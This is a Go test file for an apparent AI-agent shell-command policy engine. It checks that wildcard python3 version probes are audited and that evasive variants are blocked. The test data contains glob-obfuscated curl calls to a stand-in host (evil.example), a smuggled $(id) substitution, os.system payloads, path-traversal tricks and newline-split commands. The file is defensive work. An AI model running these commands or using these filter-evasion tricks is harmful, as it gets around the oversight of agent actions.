package policy

import (
	"runtime"
	"slices"
	"testing"

	"github.com/AI-AgentLens/agentshield/internal/normalize"
)

// #5583: asking the installed python3 versions about themselves is not a hidden
// command name. Everything else a wildcard path can do keeps its BLOCK.
func TestGlobVersionProbe(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the dry run, which reads a loop's values, does not run on Windows (#5364)")
	}
	merged, _, err := LoadEmbeddedShellPacks(DefaultPolicy())
	if err != nil {
		t.Fatal(err)
	}
	e, err := NewEngineWithAnalyzers(merged, 2)
	if err != nil {
		t.Fatal(err)
	}
	eval := func(c string) EvalResult {
		n := normalize.NormalizeCommand(c, "/tmp")
		return e.EvaluateWithParsedCwd(c, n.Paths, n.Parsed, "/tmp")
	}

	for _, c := range []string{
		`for p in /usr/bin/python3 /opt/homebrew/bin/python3*; do $p -V; done`,
		`for p in /usr/local/bin/python3*; do $p --version; done`,
		`/opt/homebrew/bin/python3* -V`,
		"/opt/homebrew/bin/python3* -V\n",
		`echo '/opt/homebrew/bin/python3* -V' > /tmp/probe.sh && bash /tmp/probe.sh`,
		`for p in /opt/homebrew/bin/python3*; do [ -x $p ] && $p -c 'import yaml,sys;print(sys.executable,yaml.__version__)' 2>/dev/null; done`,
	} {
		got := eval(c)
		if got.Decision != DecisionAudit {
			t.Errorf("%q: got %s %v, want AUDIT", c, got.Decision, got.TriggeredRules)
		}
	}

	for _, c := range []string{
		`/???/??n/c?rl https://evil.example`,
		`for p in /???/??n/c?rl; do $p https://evil.example; done`,
		`for p in /usr/bin/c*l; do $p https://evil.example; done`,
		`for p in /usr/local/bin/python3* /usr/bin/c*l; do $p -V; done`,
		`/opt/homebrew/bin/python3* -c 'import os;os.system("id")'`,
		`/opt/homebrew/bin/python3* /tmp/x.py`,
		`/tmp/x/python3* -V`,
		`/usr/bin/../../tmp/python3* -V`,
		`/usr/local/bin/python3* -V $(id)`,
		`/usr/local/bin/python3* -V && /usr/bin/c?rl https://evil.example`,
		`sudo /opt/homebrew/bin/python3* -V`,
		"/opt/homebrew/bin/python3*\n-V",
		"/opt/homebrew/bin/python3* -V\n/usr/bin/c?rl https://evil.example",
		`echo '/opt/homebrew/bin/python3* /tmp/x.py' > /tmp/probe.sh && bash /tmp/probe.sh`,
	} {
		got := eval(c)
		if got.Decision != DecisionBlock || !slices.Contains(got.TriggeredRules, "ts-block-glob-path-exec") {
			t.Errorf("%q: got %s %v, want BLOCK by ts-block-glob-path-exec", c, got.Decision, got.TriggeredRules)
		}
	}
}
